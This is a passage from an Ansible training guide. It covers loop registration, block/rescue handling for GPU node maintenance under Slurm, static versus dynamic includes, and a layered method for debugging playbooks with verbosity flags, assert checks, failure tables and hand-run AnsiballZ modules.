When a task uses both `loop:` and `register: loop_reg`, Ansible stores a dictionary with a `results` list, at `loop_reg.results`. Each element is the return dictionary for one iteration, and it includes `"item": <loop_item>`. To pull out the exit codes, use `{{ loop_reg.results | map(attribute='rc') | list }}`. To see only the failed items, use `{{ loop_reg.results | selectattr('failed', 'defined') | selectattr('failed') | list }}`.
</details>

<details>
<summary>6. Why do nested `include_tasks` loops overwrite `{{ item }}`, and how does `loop_control: { loop_var: ... }` fix it (*Ansible: Up and Running*, Chapter 10)?</summary>

By default, each `loop:` puts its current element in a variable called `item`. Suppose a playbook loops over `[vhost1, vhost2]` and calls `include_tasks: vhost-tasks.yml`. If that file also loops, over `[logs, public_http, public_https]`, the inner loop overwrites `item` and hides the outer virtual host dictionary. Setting `loop_control: { loop_var: vhost }` on the outer `include_tasks` loop renames the outer variable to `vhost`. Then `{{ vhost.domain }}` and the inner `{{ item }}` never collide.
</details>

<details>
<summary>7. How do you write a custom Jinja2 Filter Plugin (`filter_plugins/surround_by_quotes.py`) in Ansible (*Ansible: Up and Running*, Chapter 10)?</summary>

Create a Python file inside a `filter_plugins/` directory next to your playbook, or inside a role or collection. In that file, define a class named `FilterModule` with a `filters(self)` method. The method returns a dictionary that maps filter names to functions. The pattern looks like this:
```python
class FilterModule:
    @staticmethod
    def surround_by_quotes(a_list):
        return ['"%s"' % x for x in a_list]

    def filters(self):
        return {'surround_by_quotes': self.surround_by_quotes}
```
Playbooks and templates can then pipe any list into `{{ domains | surround_by_quotes | join(', ') }}`.
</details>

<details>
<summary>8. In *Ansible: Up and Running*, Chapter 10, how does `changed_when` make modules like `django_manage` or `command` report accurate change status?</summary>

Some commands and framework wrappers exit with `rc=0` whether they created new state or did nothing. Take `django_manage` with `command="createdb --noinput"`, or `scontrol`. By inspecting the registered output (`register: result`), you can tell a first run from a second one. Set `changed_when: "'Creating tables' in result.out"`, and the task reports `changed` only when tables were actually created. On later idempotent runs, it reports `ok`.
</details>

<details>
<summary>9. How do `block`, `rescue`, and `always` work, and what special variables are available inside `rescue:`?</summary>

- **`block:`** groups tasks that share keywords, such as `when`, `become` and `tags`. It works like a `try` clause.
- **`rescue:`** runs only if a task inside `block:` fails. Two special variables are available inside it: `ansible_failed_task`, the task object that failed (`{{ ansible_failed_task.name }}`), and `ansible_failed_result`, the full return dictionary of that task (`rc`, `stdout`, `stderr`, `msg`).
- **`always:`** runs after `block:` every time, and after `rescue:` if `rescue:` ran. It works like `finally:`.
</details>

<details>
<summary>10. Why does a play report `failed=0` (`rescued=1`) when a `rescue:` block finishes normally, and how do you keep the host marked as failed after rolling back?</summary>

When every task in `rescue:` succeeds, Ansible counts the error as recovered. The recap shows `rescued=1, failed=0`, the exit code is 0, and the play carries on along that host. In a fleet upgrade, where `rescue:` rolled back a broken driver, carrying on or returning a green exit code is dangerous. Instead, end the `rescue:` block with an explicit **`ansible.builtin.fail`** task, such as `msg: "Driver upgrade failed on {{ inventory_hostname }}; rolled back; node left drained"`. The rollback still runs, `always:` still collects logs, and the host stays marked as failed.
</details>

<details>
<summary>11. Why did *Ansible: Up and Running*, Chapter 10's web-app example put "Re-add server to load balancer" in `always:`, whereas our GPU node maintenance playbook puts `scontrol State=RESUME` AFTER the `block`/`rescue`?</summary>

- In a rolling-upgrade example, the `rescue:` block reverted the VM to a known-good pre-upgrade snapshot, `cs_vmsnapshot: state=revert`. The web server was therefore healthy again before `always:` re-added it to the load balancer.
- A bare-metal GPU node cannot be reverted with a hypervisor snapshot. If a failed driver or firmware update, or a failed `nvidia-smi` validation, put the node back into Slurm with `State=RESUME` in `always:`, it would become a "black hole" node. It would crash every multi-node training job scheduled onto it. So on GPU nodes, `rescue:` leaves the node `DRAIN`ed and fails, and `State=RESUME` runs only after the `block` succeeds.
</details>

<details>
<summary>12. Compare `meta: end_host`, `meta: end_play`, `meta: end_batch`, and `meta: clear_host_errors`.</summary>

- **`meta: end_host`** cleanly stops the play for this one host, when a `when:` triggers it. The host is not marked as failed or skipped in the recap.
- **`meta: end_batch`** ends the current `serial` batch early and moves on to the next batch.
- **`meta: end_play`** ends the play for all hosts at once, with exit code `0`.
- **`meta: clear_host_errors`** clears the failed state of hosts, so later plays can target them.
</details>

<details>
<summary>13. Contrast Static `import_tasks` / `import_role` with Dynamic `include_tasks` / `include_role`.</summary>

The two kinds differ in when they are processed, and that changes how tags, loops and conditions behave.

| Feature | `import_tasks` / `import_role` (Static) | `include_tasks` / `include_role` (Dynamic) |
|---|---|---|
| **When processed** | Pre-processed once at **playbook parse time** | Processed dynamically at **runtime** as execution reaches it |
| **`--list-tasks` & `--start-at-task`** | Imported tasks are visible in `--list-tasks` and targetable | Hidden until runtime |
| **`when:` behaviour** | Copied onto **every** individual task inside the imported file | Evaluated once on the `include_*` statement itself to decide whether to load the file |
| **`tags:` behaviour** | Copied onto **every** task inside the imported file | Tags on `include_*` only select the include step itself (use `apply: { tags: [...] }` to push tags to inner tasks) |
| **Loops (`loop:`) & fact-based filenames** | **Cannot** use `loop:` or fact variables in the filename | **Supports `loop:`** and runtime filenames (`"{{ ansible_facts['os_family'] }}.yml"`) |
</details>

<details>
<summary>14. How do you pass tags down to every task inside a dynamic `include_tasks` or `include_role` call?</summary>

Put the **`apply:`** keyword inside the `include_tasks` or `include_role` arguments. Tag the include statement itself as well, or tag it `always`:
```yaml
- name: Dynamically include GPU validation tasks
  ansible.builtin.include_tasks:
    file: validate_gpu.yml
    apply:
      tags: [validate]
  tags: [validate]
```
</details>

<details>
<summary>15. How do you wait for a Slurm node to finish running jobs before starting disruptive maintenance in Ansible?</summary>

First set the node to `DRAIN`, with `scontrol update NodeName={{ inventory_hostname }} State=DRAIN Reason="..."` delegated to `groups['slurm_controller'][0]`. This stops new jobs from starting on the node, while active jobs keep running until they finish. Then poll `squeue` with **`until:`**:
```yaml
- name: Wait until all Slurm jobs drain from node
  ansible.builtin.command: "squeue -h -w {{ inventory_hostname }} -o %i"
  delegate_to: "{{ groups['slurm_controller'][0] }}"
  register: active_jobs
  until: active_jobs.stdout == ""
  retries: 120
  delay: 30
  changed_when: false
```
</details>

<details>
<summary>16. How does `ansible.builtin.reboot` verify that a GPU node is truly ready after a kernel or driver reboot?</summary>

By default, `reboot` reconnects over SSH and runs `whoami`. That succeeds as soon as `sshd` starts, which can happen before the NVIDIA kernel modules or the PCIe bus have finished initializing. Add `test_command: nvidia-smi -L`, along with `reboot_timeout: 1800` and `post_reboot_delay: 30` for long server BIOS POST times. Then `reboot` keeps polling until `nvidia-smi -L` exits `0` on the rebooted host.
</details>

<details>
<summary>17. In *Ansible: Up and Running*, Chapter 11, how do `delegate_to: localhost` and `run_once: true` solve downloading artifacts onto servers that have no internet access?</summary>

Suppose the target servers sit in an isolated data-center VLAN with no internet access. The control node or a bastion can reach external mirrors through an HTTP proxy. A task with `delegate_to: localhost` and `run_once: true`, plus `become: false` and `environment: { https_proxy: ... }`, downloads the binary once onto the control node, with `get_url: url=... dest=/tmp/goss`. The very next task uses `copy: src=/tmp/goss dest=/usr/local/bin/goss mode='0755'` to send it over SSH to all target hosts.
</details>

<details>
<summary>18. Why should you never replace `wait_for` or `until` polling with a fixed `pause: { seconds: 60 }`?</summary>

A fixed `pause: { seconds: 60 }` is both too slow and too fragile. If a service restarts in 2 seconds, the playbook wastes 58 seconds doing nothing. If a heavy node or a cold cache takes 65 seconds to start, the playbook moves on at 60 seconds and fails. Poll the real readiness condition instead. Use `wait_for` to check for an open TCP port, a file, or a regex in a log, or use `uri` or `command` with `until:`, `retries:` and `delay:`.
</details>

<details>
<summary>19. How does the interactive `debug` strategy (`strategy: debug` or `ANSIBLE_STRATEGY=debug`) work when a task fails?</summary>

When a play sets `strategy: debug`, or `ANSIBLE_STRATEGY=debug` is set, Ansible pauses as soon as a task fails. It opens an interactive `(debug)` prompt on the control node. The same applies when `debugger: on_failed` is set on a play, block or task. From the prompt, you can inspect the failure and the variables, for example with `p result._result`, `p task.args` or `p task_vars['nvidia_driver_branch']`. You can also change arguments or variables in memory, such as `task.args['name'] = 'chrony'`. Then type **`redo`** to run the task again on the spot, or **`continue`** or **`quit`**.
</details>

<details>
<summary>20. Summarize the six layers of defense in a production-grade fleet rollout playbook.</summary>

1. **Pre-flight `assert` gates (`pre_tasks`):** Check the required variables, the supported OS and hardware, and the change ticket before you touch any host.
2. **Progressive batching (`serial: [1, "10%", "25%"]`):** Test a 1-node canary first, before you expand the batch size.
3. **Scheduler or load-balancer drain (`scontrol State=DRAIN` with a `squeue` poll):** Evacuate workloads gracefully before you change the node.
4. **Structured `block` / `rescue` / `always`:** Roll back on failure, collect `journalctl` diagnostics in `always`, and leave failed nodes `DRAIN`ed.
5. **Active post-change validation (`nvidia-smi`, DCGM, NCCL):** Prove that the hardware and services are healthy before you run `State=RESUME`.
6. **Fleet circuit breaker (`max_fail_percentage: 5`):** Stop the line automatically if batch failures exceed the threshold.
</details>

## 4.10 Debugging Ansible playbooks

### 1. A layered method

A playbook fails at 4 PM on a Friday. The error message is long, and it points at a task you did not write. Debugging goes faster when you work through layers, starting with the cheapest question: does the file even parse? Each layer below rules out one class of problem before you move to the next, so you never fix the wrong thing first.

Your playbook fails with a long message that does not say much. Where do you look first? The flowchart below sorts the failure into a layer, so you check the most likely cause before anything else. Read it from the top, and let each yes or no send you one step closer to the layer.

Think of the flowchart as a set of drawers. You open the first drawer that could hold your problem, and you open the next one only when the first is empty. The first question is about parsing, because a file that does not parse never runs a single task. Every later question would be asking about a playbook that Ansible never managed to load. The connection question comes next. A host you cannot reach cannot tell you anything, and its error hides the real state of the machine. The data and privilege questions follow. The application layer comes last. It is the layer people blame first, and it is the least often the real cause, because a command that fails on the host usually fails for a reason that the earlier layers would have shown you.

Four questions help you narrow the search, and you should ask them in order. **When** did it fail: before tasks, at a task, in a handler, or after? **Where** did it fail: on all hosts, some hosts, or one? **What changed** since the last good run: code, inventory, versions or target state? **Can you reproduce it** on one host, using `--limit` and `-vvv`? Differences between failing and passing hosts give the most useful clue. Compare the OS version, Python, facts, variables and network path. Before you change anything, put one failing host next to one passing host.

Here is how the four questions work on a realistic case. Suppose a driver task fails on only three of the 200 nodes. The *when* answer is that it failed at a task, not during parsing, so the first drawer is closed. The *where* answer is three hosts, which tells you the cause is probably something those three have and the others lack. The *what changed* answer is that those three were re-imaged last week. When you reproduce on one of them with `--limit` and `-vvv`, the output shows a missing package, and the failure belongs to the privilege or module layer. The playbook was never wrong. The machine state was, and the flowchart got you there without a guess.

### 2. Verbosity and output

The default output shows that a task failed, but not why. Verbosity flags reveal more of the run. You choose how much to read based on how stuck you are, starting small and adding detail only when the smaller view leaves a question open.

Imagine a task that fails on one host out of twenty. The default output says the task failed, and that is all it says. It does not show the command Ansible tried, the text the remote program printed, or the value of a variable that the task used. You can think of the verbosity flags as zoom levels on a map. At the default level you see the country outline. Each extra `v` brings in another layer of roads, then towns, then individual buildings. You do not need the street view for every problem, so you start at the default and move down one level when the view leaves a question open. The flags below add detail one level at a time, so pick the level that answers your question.

| Flag | Shows |
|---|---|
| (none) | Task names, results, recap |
| `-v` | Module return data (registered values, `rc`, `stdout`, `stderr`) |
| `-vv` | Adds task paths and `false_condition` for skipped tasks, file loading |
| `-vvv` | Adds connection details: SSH command lines, remote temp paths, module args |
| `-vvvv` | Adds connection plugin internals (SSH debug), plugin loading; very noisy |
| `-vvvvv` | Everything including WinRM/SSH raw debugging |

A few `ansible.cfg` settings make the output easier to read.

```ini
[defaults]
stdout_callback = yaml
callbacks_enabled = timer, profile_tasks, profile_roles
display_skipped_hosts = false
log_path = ansible.log
```

A callback is the part of Ansible that decides how results are printed. The default callback prints each result on one line, which is fine for a short result and hard to read for a long one. Here is why the settings above help. The `yaml` callback shows multi-line values clearly. A stack trace or a long `stdout` block stays readable, and you do not have to decode `\n` sequences by eye. Newer releases use `result_format = yaml` with the default callback, which gives you the same benefit without changing the printer. The `callbacks_enabled` line adds timing, so every run tells you how long each task took. Hiding skipped hosts shortens the output, which matters when a 200-node run prints a line for every host. The log file keeps a persistent record after the terminal scrolls away. The record may also hold secrets, because Ansible writes what it printed, so mark any task that handles a password with `no_log`.

In a CI pipeline, the terminal is a log file, and colour codes turn into noise. Set `ANSIBLE_NOCOLOR=1` in CI logs to keep the text clean. A person reads a text log, but a script reads a JSON log. For machine-readable output, use `ANSIBLE_STDOUT_CALLBACK=json` or `ansible.posix.json`, which print one JSON document at the end of the run. A script can then load that document and count the failures without any text matching. You can also use `ansible.posix.jsonl`, which writes one JSON object per event, or send events to a log pipeline that your team already watches.

Choose the verbosity level by the question you are asking. Use `-vvv` when you want the SSH command line or the module arguments, because those show what Ansible tried to do on the wire. Use `-vvvv` only for connection internals, because the output at that level is very long and most problems are visible at `-vvv`.

### 3. The `debug` and `assert` modules

A variable is not what you expected, so you ask the run to print it. The `debug` module prints values, and `assert` stops the run with a clear message when a condition is false. Both turn a silent wrong value into a visible fact you can act on.

Sometimes the quickest fix is to look at what Ansible actually sees. A value that looks right in your YAML can arrive as something else once it is templated. The `debug` and `assert` modules let you print the value and stop the run early when it is wrong.

```yaml
- name: Look at a variable
  ansible.builtin.debug:
    var: nccl_env                               # prints name and value; no braces needed

- name: Look at an expression
  ansible.builtin.debug:
    msg: "{{ inventory_hostname }} has {{ gpu_count | default('unset') }} GPUs in groups {{ group_names }}"
  verbosity: 1                                  # only shown with -v or more: leave in the code safely

- name: Dump all variables for one host (careful: secrets)
  ansible.builtin.debug:
    var: hostvars[inventory_hostname]
  when: inventory_hostname == 'gpu001' and debug_dump | default(false)

- name: Fail early with a useful message
  ansible.builtin.assert:
    that:
      - gpu_count is defined
      - gpu_count | int in [4, 8]
    fail_msg: "gpu_count must be 4 or 8 for {{ inventory_hostname }}, got {{ gpu_count | default('undefined') }}"
    quiet: true
```

The `debug` module prints values after templating, which means after Jinja has filled in the braces. That timing is the reason it is so useful. Suppose you pass `-e gpu_count=8` on the command line and then compare it with a number in a `when:` test. Looking at your YAML tells you nothing about whether the value arrived as a number or as the text `"8"`. The `debug` module shows you what the task received, so a typing problem becomes visible. The same is true for a string `"False"` where you expected a boolean. Because that string is not empty, it counts as true in a plain `when:` test, and the task runs when you meant it to be skipped. Use `verbosity:` to keep helpful diagnostics in the code permanently, because they stay silent on normal runs and appear only when someone asks for more output. For structured output, pass the value through `to_nice_json` or `to_nice_yaml`, which turns a dictionary into a readable block. Never leave debug output of secrets in committed code or CI logs.

The `assert` module is the other half of the pair. Where `debug` shows you a value, `assert` checks a condition and stops the run with your own message when the condition is false. Put it at the top of a role, where a missing variable would otherwise surface far away as a template error. Pair `ansible.builtin.stat` with `ansible.builtin.assert` when the task depends on a file. `stat` looks at the filesystem and reports what it finds. Registering `stat: path=/etc/nginx/conf` into `st` returns a `st.stat` dictionary, which is a set of facts about that path. The fields you will assert on most are `exists`, `isdir`, `isreg`, `mode`, `pw_name`, `size` and `checksum`, which is a SHA-1 fingerprint of the file's contents. Checkpoint question 5 lists them all. You can assert on them directly, as in `assert: { that: [st.stat.exists, st.stat.isdir, st.stat.pw_name == 'root'] }`.

Put the `stat` and `assert` pair in front of any task that depends on the file, so a bad state fails with a clear message. Without the pair, a missing config file usually shows up three tasks later, as a service that refuses to start. With the pair, the run stops at the exact line that found the problem, and the message says which file was wrong and what value it had.

### 4. Controlling the run while investigating

Sometimes you want to stop at one task, run only the failing part, or step through each task and decide what happens next. The controls below narrow the run to the spot where the problem lives, so the rest of the fleet is not touched while you look.

You do not always need to run a whole playbook to learn what it will do. Ansible has flags that stop, list or limit the run, so you can see the effect before anything changes on a host.

```bash
ansible-playbook site.yml --syntax-check                    # parse only
ansible-playbook site.yml --list-tasks --list-tags --list-hosts
ansible-playbook site.yml --check --diff --limit gpu001     # what would change
ansible-playbook site.yml --step                            # confirm every task (y/n/c)
ansible-playbook site.yml --start-at-task "Install driver"  # resume mid-playbook (skips earlier tasks and their set_fact)
ansible-playbook site.yml --limit @site.retry               # rerun only failed hosts (enable retry files or write failures yourself)
ansible-playbook site.yml -t config -l gpu001               # one tag on one host
ansible-playbook site.yml -e debug_dump=true -vv
ansible gpu001 -m ansible.builtin.setup -a 'filter=ansible_default_ipv4'      # inspect facts
ansible gpu001 -m ansible.builtin.command -a 'which python3' -vvv            # test connectivity & interpreter
```

Each line answers one question, from a syntax check to a connectivity test. Read the list from the top, because the early lines cost almost nothing and they rule out the cheapest mistakes. A syntax check touches no host at all. A `--list-tasks` run shows you what the playbook would do without doing it. A `--check --diff` run goes further and reports what would change on the host you named, still without changing it. When you are ready to act, `--limit` keeps the blast radius small, so one host gets the change while the rest of the fleet waits.

The `--step` flag is useful when you do not yet trust the order of a playbook. Ansible pauses before each task and asks what to do, and you answer yes, no or continue. It is slow, but it gives you a chance to stop before a task that you suspect is dangerous. The `-e debug_dump=true` line pairs with the `debug` task from section 3, so you can switch on a dump only when you need it. The last two lines are the ad hoc commands. They run one module against one host, which is the fastest way to ask a single question, such as "what is this host's default address?" or "which Python does this host use?"

Be careful with `--start-at-task` and tags, though. They skip the earlier tasks, and those tasks may have set facts or variables that later tasks need. Picture a `set_fact` near the top of a play that computes the GPU driver branch. If you start the run at the driver task, that `set_fact` never executes, and the driver task fails on an undefined variable. The error looks real, but it comes from your shortcut and not from the host. To avoid that, reproduce the problem with only the context it needs, such as a `set_fact` in a scratch play or the `-e` values.

### 5. Classifying common failures

Failures come in layers, and each layer leaves its own signature. An unreachable host is a connection problem, a missing variable is a templating problem, and a permission error is a privilege problem. Naming the layer first saves the time you would otherwise spend applying the wrong fix.

Consider a plumber who is called to a house with no water. A plumber who opens the wall first and finds no pipe has wasted an hour. The better habit is to check the meter outside, then the valve, then the pipe. Error messages work the same way. The text of an error tells you where the run was when it broke, and that tells you which layer to inspect. An error that appears before any task runs points at the file. An error that says `UNREACHABLE` points at the path to the host. An error that appears inside a task, with a `FAILED` status, points at the task's arguments, the privilege it ran with, or the command it ran on the host.

An error message appears in your terminal, and the next step depends on which layer produced it. The tables below pair common messages with what they mean and how to fix them. Find the table for the layer where the failure happened, then match the message to a row. If no row matches, go back to the flowchart in section 1 and ask the four questions again.

#### Parse and templating errors before execution

These errors stop the run before any task starts, so no host is touched. That is good news, because nothing has changed yet and you can fix the file and try again at no cost. Look at the line Ansible reports, and remember that the real mistake is often on the line before it. YAML reads a file top to bottom, and a missing quote on one line can leave the parser confused about the line after it. Reporting that confusion on the next line is the parser doing its best. A quick way to check is `yamllint` on the file, which points at the spot where the structure first went wrong.

| Message | Meaning | Fix |
|---|---|---|
| `ERROR: Syntax Error while loading YAML` / `mapping values are not allowed here` | Bad YAML: unquoted colon, indentation, tab | Quote strings; `yamllint`; check the line shown (the real error is often the line before) |
| `found unacceptable key (unhashable type)` | A value like `{{ var }}` unquoted at start of a line is parsed as a mapping | Quote: `"{{ var }}"` |
| `ERROR: 'xxx' is not a valid attribute for a Task` | Misspelled keyword or module argument at wrong indentation | Check module/keyword names (`ansible-doc -t keyword -l`) |
| `couldn't resolve module/action 'foo'` | Module/collection not installed or not FQCN-resolvable | `ansible-galaxy collection list`; install; use FQCN |
| `The task includes an option with an undefined variable` | A variable is undefined at templating time | `default()`, `is defined`, check precedence/scope/typos |
| `template error while templating string: unexpected '}'` | Unbalanced braces/quotes in Jinja | Reproduce in a `debug` task; use `{% raw %}` for literal braces |
| `AnsibleUndefinedVariable: 'dict object' has no attribute 'x'` | Wrong key or the object is a different shape than assumed | `debug: var=` the parent; `default({})` chains |
| `conditional check failed` / `Conditional result was derived from a non-boolean` | `when:` evaluated a string/undefined | Cast with `\| bool`; fix expression |

#### Connection layer (UNREACHABLE)

The task never reached the host. The question is whether Ansible can open an SSH session as the user it expects, and the checks below answer that one step at a time, from the network up to the login. SSH is the secure shell, the encrypted remote login that Ansible uses by default. Each step builds on the one before. First the name must resolve to an address. Then a packet must reach the port. Then the server must accept the handshake, and finally the login must succeed. A failure at one step makes every later step impossible, so a login error tells you nothing if the network is still down.

When a host is `UNREACHABLE`, Ansible never got a working SSH session. Think of it as a phone call that never connects. Maybe the number is wrong, maybe the line is down, or maybe someone answers and then refuses to let you in. The table lists the usual symptoms, and each one points at a different cause. Start with the symptom you see, not with a guess at the cause. The table tells you which step failed, and each step has its own check.

| Symptom | Cause | Check |
|---|---|---|
| `Permission denied (publickey,password)` | Wrong user/key, key not authorised, agent has too many keys (`Too many authentication failures`) | `ssh -vvv user@host`; `ansible_user`; `IdentitiesOnly=yes`; `ssh-add -l` |
| `Host key verification failed` | New/changed key | Investigate; fix `known_hosts`; do not disable globally |
| `Connection timed out` / `No route to host` | Network, firewall, wrong IP | `nc -vz host 22` (or `nc hostname 2222` to read the `SSH-2.0-OpenSSH_...` banner), route, bastion `ProxyJump`, tcpwrappers (`/etc/hosts.allow`), SELinux |
| `Could not resolve hostname` | DNS | Use `ansible_host`, fix DNS/`/etc/hosts` |
| `Connection closed by remote host` / `kex_exchange_identification` | sshd rate limits (`MaxStartups`), fail2ban banning the control node | Lower `forks`, raise MaxStartups, whitelist controller |
| Hangs for a long time then fails | Reverse DNS delays (`UseDNS`), unreachable sudo prompts, `-k` password prompts | `timeout`, disable `UseDNS`, check prompts with `-vvvv` |
| `Failed to create temporary directory` | Home not writable, full disk, `noexec` mount on tmp, `remote_tmp` | Set `remote_tmp`, check `df`, mount options |
| `Shared connection to host closed` with output truncated | Output after SSH closed; tty issues | Pipelining, `-o ControlPersist`, check `requiretty` |

Some SSH problems come up again and again. The first is a changed host key. A host key is the fingerprint a server presents so that your client knows it is talking to the same machine as before. Your client saves that fingerprint in `known_hosts` the first time it connects. Picture a receptionist who has your photo on file. When a stranger arrives wearing the same name badge, the receptionist should stop and ask questions. That is the protection working, not a bug. When a lab VM (`192.168.33.10`) is destroyed and recreated, or a bare-metal GPU node is re-imaged, its Ed25519 host key changes. OpenSSH then aborts with `Host key verification failed`, and the warning `WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED` appears. The safe move is to confirm that the rebuild was expected, then replace the old entry. Remove the stale key entry, then record the new host key cleanly:

```bash
ssh-keygen -R 192.168.33.10
ssh-keyscan -H 192.168.33.10 >> ~/.ssh/known_hosts
```

The second is hardening. Hardening means making a host harder to misuse. Think of it as changing the locks on a building so that only the people with the right keys can enter, and only through the right door. On production hosts, enforce `PasswordAuthentication no` and `PermitRootLogin no` in `/etc/ssh/sshd_config`. The first setting turns off password logins, so a guessed password cannot open the host. The second stops anyone from logging in directly as root. Deploy the automation SSH public keys with `ansible.posix.authorized_key`, which adds a key to the list of keys the host trusts. Use **`key_options: 'no-port-forwarding,from="93.184.216.34"'`** to limit the key to connections from the control node or bastion IP, and to turn off SSH port forwarding. A bastion is a jump host, a single machine that sits between your network and the private ones, and every login goes through it. Port forwarding lets a connection tunnel through the host to somewhere else, which an automation key has no reason to do. Add **`exclusive: true`** so that any unauthorized keys are removed from `~/.ssh/authorized_keys`. Without that flag, an old key from a departed admin keeps working quietly, because the task only adds keys and never removes them.

The third is agent forwarding on `git` tasks. An SSH agent is a small program on your laptop that holds your private key, so the key never has to be copied to a server. Agent forwarding lets a remote host ask your agent to sign a request on its behalf. That is how a remote host can clone a private repository without storing a key of its own. If a `git` task on a remote host fails with `Permission denied (publickey)` while cloning a private repository (`git@github.com:...`), work through three checks. Check 1 is `ssh-add -L`, which confirms that your key is loaded in the local agent. Check 2 confirms that `ForwardAgent=yes` is active, which you see in the `SSH: EXEC` line of `ansible web -vvv -m ping`. Check 3 is about privilege, and it is the one that catches most people. Make sure the `git` task does **not** set `become: true`. Here is why. The forwarded agent socket is a path that exists only in your login session, and it is passed through an environment variable called `SSH_AUTH_SOCK`. When `sudo` starts a command as root, it builds a fresh, clean environment, and that variable is dropped unless `sudoers` keeps it through `env_keep`. The `git` process then has no agent to ask, and the clone fails with a message that looks like a key problem. The key was fine. The environment was not. Check (3) is the one people miss most often, so check it early.

#### Privilege and module layer

The connection worked, but the task could not do its job. Picture a delivery driver who reaches the building but has no key to the loading dock. The driver got there, and the door still stays shut. The usual causes are missing root rights, which is the key to the dock, or a module that depends on a package the target does not have yet, which is a tool the driver forgot to bring. Ansible's `become` setting is the way a task asks for root rights, usually through `sudo`. Check the privilege first, because it is the more common of the two. If the privilege is right, the module itself is the next suspect.

| Symptom | Cause | Fix |
|---|---|---|
| `Missing sudo password` | sudo requires password | `-K`/`ansible_become_password`, or passwordless sudo for the automation user |
| `sudo: a terminal is required` / `no tty present` | `requiretty` or missing tty | Remove `requiretty` for the user; enable pipelining |
| `/bin/sh: 1: /usr/bin/python: not found` or module needs Python | No/wrong interpreter | `ansible_python_interpreter`, bootstrap with `raw`, `interpreter_python=auto_silent` |
| `Failed to set permissions on the temporary files` | become to unprivileged user without ACL support | Install `acl`, use `pipelining`, or `allow_world_readable_tmpfiles` (understand the security impact) |
| `MODULE FAILURE` with a Python traceback | Module bug, missing target library (e.g. `psycopg2`, `docker` SDK), version mismatch | Read the traceback; install the dependency on the *target* (or the controller for local modules); upgrade collection |
| Module works with `command` but not the dedicated module | Different environment, locale, PATH, SELinux | `environment:`, `-vvv` to see env, run manually |
| `apt` lock / `dpkg` locked | Another package process running (unattended-upgrades) | `lock_timeout`, wait, disable the competing job |
| `Unsupported parameters for (module) module: foo` | Argument name wrong or from a newer collection | `ansible-doc <module>`; align collection version |

#### Application layer

The task succeeded, but the service it started is still broken. Ansible reports on the module, not on the application, so you check the application directly. A green recap only means the module did its job. Think of a mechanic who replaces a part and marks the job as done. The work order is closed, but the car still makes the noise. The module ran correctly, and the application underneath it did not behave.

Suppose a `command` or `shell` task fails. Copy the exact command from the `-vvv` output, then run it on the host as the same user, in the same environment and working directory. You can do that with `sudo -u user -i`, which starts a login shell as that user, so the environment matches what the task saw. Most problems at this layer are plain command problems, such as a wrong `PATH`, a missing package, a kernel module that is not loaded, or a GPU in a bad state. A quick check with `nvidia-smi` shows whether the GPU answers at all. When a failure does not match any row above, run the command by hand and see whether it fails the same way. If it fails by hand, the bug is in the command or the host. If it works by hand but fails under Ansible, go back to the environment checks from section 5, because the difference is in what the task received.

### 6. Reproducing a module run by hand

When a module fails in a way the logs do not explain, you can run the same code yourself on the target. Reproducing it removes Ansible from the picture and shows what the module actually saw on that machine, which is often the missing piece. It is a bit like taking an engine out of a car and running it on a test bench. The engine is the same engine, but now you can see the gauges, and nothing else in the car is in the way.

Ansible does not send your module as plain Python. It packs the module and its arguments into a self-contained bundle, which Ansible calls an AnsiballZ wrapper, and then runs that bundle on the target. The wrapper is a zip file with a small Python header. Normally Ansible deletes the wrapper when the task ends, so you never see it. A module fails with a traceback you cannot explain from the controller side. Run the module on the target yourself, where you can add prints or step through it. Setting `ANSIBLE_KEEP_REMOTE_FILES=1` keeps the module wrapper on the target, and the output shows where it lives.

```bash
ANSIBLE_KEEP_REMOTE_FILES=1 ansible gpu001 -m ansible.builtin.copy -a "src=./x dest=/tmp/x" -vvv
# the output shows the remote path: /home/automation/.ansible/tmp/ansible-tmp-.../AnsiballZ_copy.py
ssh gpu001
cd /home/automation/.ansible/tmp/ansible-tmp-*/
python3 AnsiballZ_copy.py explode     # unpack the module and its arguments (args file) into ./debug_dir
python3 AnsiballZ_copy.py execute     # run it with a debugger or modify the source
```

Walk through what happened in the commands above. The first command runs the copy module on `gpu001` and keeps the wrapper on disk, and `-vvv` prints the remote path where it landed. You log in to the host and change into that folder. The `explode` step unpacks the bundle into a readable folder, so you can see the module's Python source and the JSON file that holds its arguments. The `execute` step runs the module the same way Ansible would, which is the moment to add a `print` or to start `pdb`, the Python debugger. Because you are on the target, the module sees the real files, the real `PATH` and the real permissions, so a difference from the controller shows up immediately.

This works for any module, and it lets you add `print` statements or run under `pdb` on the target. For `ansible-playbook`, set the same environment variable, and use `-vvvv` to see how Ansible invoked SSH. For a custom module, pass a JSON args file directly, as in `python mymodule.py args.json`. See 4.15. Clean up the kept files afterwards. The wrapper holds the arguments you passed, and on a host that handles secrets those arguments may include a password, so delete the folder when you finish.

### 7. Debugging variables and templates

Most playbook bugs are variable bugs in disguise. A value is missing, a type is wrong, or a template renders something unexpected. Print the value before you change the logic. Guessing at the logic is how a small bug turns into a larger one. A common story goes like this. Someone writes `when: gpu_count > 4` and passes `-e gpu_count=8` on the command line. The test seems to pass, and the run looks fine. Later someone passes the value from a CSV file, which arrives as the text `"8"`. Now the same comparison receives text, and the `when:` line fails with a type error that points at the condition and says nothing about the CSV file. The code did not change. The type of the value did, and a `type_debug` check would have shown it right away.

A variable can hold one value in one place and a different one somewhere else. Ansible has many places where a variable can be defined, and it picks one of them by a precedence order. A value in an inventory file is one place, and a value in a role's `defaults/` folder is another. The checks below show which value wins, how a template renders, and what type the value has.

- **Which value is used?** Run `ansible-inventory --host`, add a `debug: var=...` task, use `-vvv`, and run a repo-wide `grep`. Remember the precedence rules from 4.5. `-e` and role `vars/` override most things, and dictionaries replace.
- **Render a template locally.** Run `ansible localhost -m ansible.builtin.template -a "src=x.j2 dest=/tmp/out" -e @vars.yml`, then inspect `/tmp/out`. Or use `ansible all -m debug -a "msg={{ lookup('template', 'x.j2') }}"` to render with host context.
- **Inspect types** with `{{ var | type_debug }}`. It shows `str`, `int`, `bool`, `list`, `dict` or `AnsibleUnsafeText`.
- **Check that facts exist** with `ansible host -m setup -a filter=ansible_distribution*`.
- **Conditions.** Add a `debug` task that prints the expression you use in `when:`, such as `msg: "{{ (gpu_count | int) > 4 }}"`. With `-vv`, skipped tasks print their `false_condition`.
- **Loops.** Print `item` by temporarily removing the `loop_control: label` setting. Then `register` the loop and print `results`.
- **Idempotency problems.** Run the playbook twice with `--diff -v`, and find the task that changes. For `lineinfile`, check the regex against the file. For `template`, read the diff. For `command`, add `changed_when`.

